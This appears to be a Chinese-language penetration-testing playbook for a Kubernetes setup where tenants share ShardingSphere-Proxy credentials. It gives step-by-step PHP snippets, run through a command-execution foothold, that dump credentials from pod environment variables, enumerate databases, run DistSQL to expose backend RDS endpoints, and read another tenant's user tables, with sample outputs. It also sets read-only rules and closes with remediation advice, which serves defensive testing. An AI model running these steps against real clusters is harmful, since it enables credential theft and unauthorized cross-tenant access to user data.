# ShardingSphere-Proxy 跨 namespace 共用凭据 → 跨租户数据库读取

## 0. 适用画像（先判是不是这类环境）

- K8s / EKS 上按租户（p1/p2/p3/p4…）或环境分 namespace，每个 namespace 一套
  `shardingsphere-proxy` Service + 一套业务 pod。
- 业务 pod 的 env 里直接注入 `GAME_MID_DB_USERNAME` / `GAME_MID_DB_PASSWORD` /
  `SHARDINGSPHERE_PROXY_SERVICE_HOST|PORT` 这类变量。
- 集群内没有 NetworkPolicy，Service ClusterIP / NodePort 跨 namespace 全通。
- proxy 版本 5.5.1（握手 banner 伪装成 MySQL 5.7.22，别被版本号骗了）。

前置能力：拿到**任意一个**能执行系统命令或脚本的 pod（本案例是应用管理后台的
crontab type=4 命令通道 → 以 root 身份跑 PHP eval），不需要 k8s API 权限。

## 1. 取凭据（在租户 A 的 pod 内）

```php
// PHP eval in pod
foreach (getenv() as $k => $v) {
    if (preg_match('/SHARD|GAME_MID|DB_/i', $k)) echo "$k=$v\n";
}
```

实测回显（口令已脱敏）：

```
SHARDINGSPHERE_PROXY_SERVICE_HOST=172.20.121.27
SHARDINGSPHERE_PROXY_PORT=3307
GAME_MID_DB_HOST=shardingsphere-proxy.<tenantA>.svc.cluster.local
GAME_MID_DB_USERNAME=sharding
GAME_MID_DB_PASSWORD=<REDACTED>
GAME_MID_DB_DATABASE=mid_db
```

要点：`*_DB_HOST` 是集群内 DNS，`*_SERVICE_HOST` 才是可直连的 ClusterIP；
两者都记下来（DNS 名可用于跨 namespace 解析，ClusterIP 用于裸 socket 探活）。

## 2. 探活 + 协议定性（1 发即可）

```php
$f = fsockopen('<proxy-ip>', 3307, $e, $s, 5);
echo fread($f, 120);
```

判据：

```
OK|"5.7.22-ShardingSphere-Proxy 5.5.1"
```

- 出现 `ShardingSphere-Proxy` → 目标就是这个中间件，后面按 proxy 语义打。
- 出现纯 `5.7.22` 且无后缀 → 可能是真 MySQL，路线要换。
- 连不上 → 先确认是 pod 网络策略还是 IP 写错（换本 namespace 的 ClusterIP 做正控）。

## 3. 认证 + 找真实逻辑库（关键陷阱）

```php
// 先不带 dbname
$pdo = new PDO('mysql:host=<proxy-ip>;port=3307', 'sharding', '<REDACTED>');
echo $pdo->query('select version(), current_user()')->fetch(PDO::FETCH_NUM)[0], "\n";
foreach ($pdo->query('show databases') as $r) echo $r[0], "\n";
```

实测输出：

```
5.7.22-ShardingSphere-Proxy 5.5.1
sharding@%
information_schema
mysql
p2_mid_db          <-- 真正可用的逻辑库
performance_schema
shardingsphere     <-- proxy 元数据库
sys
```

**陷阱**：env 里写的是 `GAME_MID_DB_DATABASE=mid_db`，直接拿它连会报
`SQLSTATE[HY000] [1049] Unknown database 'mid_db'`。真实库名带租户前缀
（`p<K>_mid_db`）。所以第 3 步必须裸连一次 `SHOW DATABASES` 拿库名，再重连。

## 4. DistSQL：证明有管理面权限（不只是能登录）

```php
$pdo = new PDO('mysql:host=<proxy-ip>;port=3307;dbname=p2_mid_db', 'sharding', '<REDACTED>');
foreach ($pdo->query('SHOW STORAGE UNITS') as $r) print_r($r);
foreach ($pdo->query('SHOW SHARDING TABLE RULES') as $r) print_r($r);
```

实测输出（结构，端点已脱敏）：

```
ds_0 | MySQL | <rds-endpoint> | 3306 | p2_cc_game            | 30000
ds_1 | MySQL | <rds-endpoint> | 3306 | p2_cc-stat
ds_2 | MySQL | <rds-endpoint> | 3306 | p2_asset
ds_3 | MySQL | <rds-endpoint> | 3306 | p2_cc-account-center

user_account | ds_0.user_basic_info_${0..99}
user_asset   | ds_2.user_asset_${0..19}
mobile_phone | ds_3.mobile_phone_${0..99}
```

判据：能执行 `SHOW STORAGE UNITS` = 该账号拿的是 proxy 管理类权限（DistSQL 未收紧），
可直接读出底层真实 RDS 端点与分片规则；此时即使后续读表被限，信息面也已足够。

注意：`shardingsphere` 元数据库里只有 `cluster_information` / `sharding_table_statistics`，
**不含**数据源口令 —— 别指望从元数据库再套一层凭据。

## 5. 数据面只读取证

```sql
select count(*) from user_account;    -- 227
select count(*) from user_asset;      -- 361
select count(*) from mobile_phone;    -- 136
```

只做 count 即可固证，不要 dump 明细（合规 + 降低噪音）。

## 6. ★ 跨租户决定性一步

在**租户 B** 的 pod（`<tenantB>` namespace，pod IP `<p4-pod-ip>`）里，环境变量同样是
`GAME_MID_DB_USERNAME=sharding` / `GAME_MID_DB_PASSWORD=<REDACTED>`，本 namespace 的
proxy 是另一个 ClusterIP。此时**不要**连自己的 proxy，连第 3 步拿到的 **租户 A 的 proxy**：

```php
$p = new PDO('mysql:host=<tenantA-proxy-ip>;port=3307;dbname=p2_mid_db', 'sharding', '<REDACTED>');
echo 'OK|v=' . $p->query('select version()')->fetchColumn()
   . '|ua=' . $p->query('select count(*) from user_account')->fetchColumn();
```

实测回显：

```
OK|v=8.0.42-ShardingSphere-Proxy 5.5.1|ua=227
```

即：从租户 B 的负载里，用 B 自己 env 里的口令，读到了租户 A 的 `user_account` 数据
（且计数与本租户 proxy 内读到的 227 完全一致）→ 跨租户越权成立。

> 版本差异提示：第 2 步 banner 是 `5.7.22-ShardingSphere-Proxy 5.5.1`，
> 第 6 步 `select version()` 返回 `8.0.42-ShardingSphere-Proxy 5.5.1`。
> 两者都是正常现象（握手协议版本 vs 后端 MySQL 版本），不要因为不一致就判否。

## 7. 判据汇总（三条全过才算成立）

1. 租户 B 的 pod 用同一口令连**租户 A 的 ClusterIP** 认证成功（不是 Access denied）。
2. 返回的 `select count(*)` 与在租户 A pod 内读到的值一致（证明打的是同一份数据）。
3. 该 ClusterIP 在租户 B namespace 内确实可达（若不通，说明有 NetworkPolicy，本条不成立）。

## 8. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| `[1049] Unknown database 'mid_db'` | 用了 env 里的库名，实际库名带租户前缀，先裸连 `SHOW DATABASES` |
| `[1045] Access denied` | 口令来自另一个租户/另一套 Secret，或口令已轮换；回到自己 pod 再 dump 一次 env |
| `[2002] Connection timed out` | 有 NetworkPolicy 或该 IP 不是本集群路由；先用自己 namespace 的 proxy 做正控 |
| 握手无 `ShardingSphere-Proxy` 字样 | 打到了真 MySQL / RDS，不是 proxy，路线不同（改测数据库弱口令） |
| 认证成功但 `SHOW STORAGE UNITS` 报权限错 | 该账号只有数据面权限，仍可继续读表；只是拿不到底层端点 |
| 跨租户那一步返回的数据与租户 A 不一致 | 可能命中了同名库的另一套部署，核对 `current_user()` 与 proxy 版本后缀 |

## 9. 纪律

- 全程只读：`SELECT` / `SHOW` / DistSQL `SHOW`，不写、不建表、不删数据。
- 请求**在 pod 内**发出，不要从本机直连 ClusterIP（不通且留痕位置错）。
- 探活每端点 1 发；串行、间隔 ≥3s。
- 自建的测试任务/临时记录（如后台里建的任务 ID）用完 DELETE 清理。

## 10. 修复建议（交付侧）

- 每租户独立 DB 账号，口令由 per-namespace Secret 下发，禁止同模板共用。
- 对 proxy 的 `sharding` 账号收紧 DistSQL（禁 `SHOW STORAGE UNITS` 等管理命令）。
- 各 namespace 加 NetworkPolicy，只允许本 namespace 访问本租户 proxy。
- 取消对业务 pod 的明文 env 注入，改挂 Secret 文件或 Vault/IRSA 动态凭据。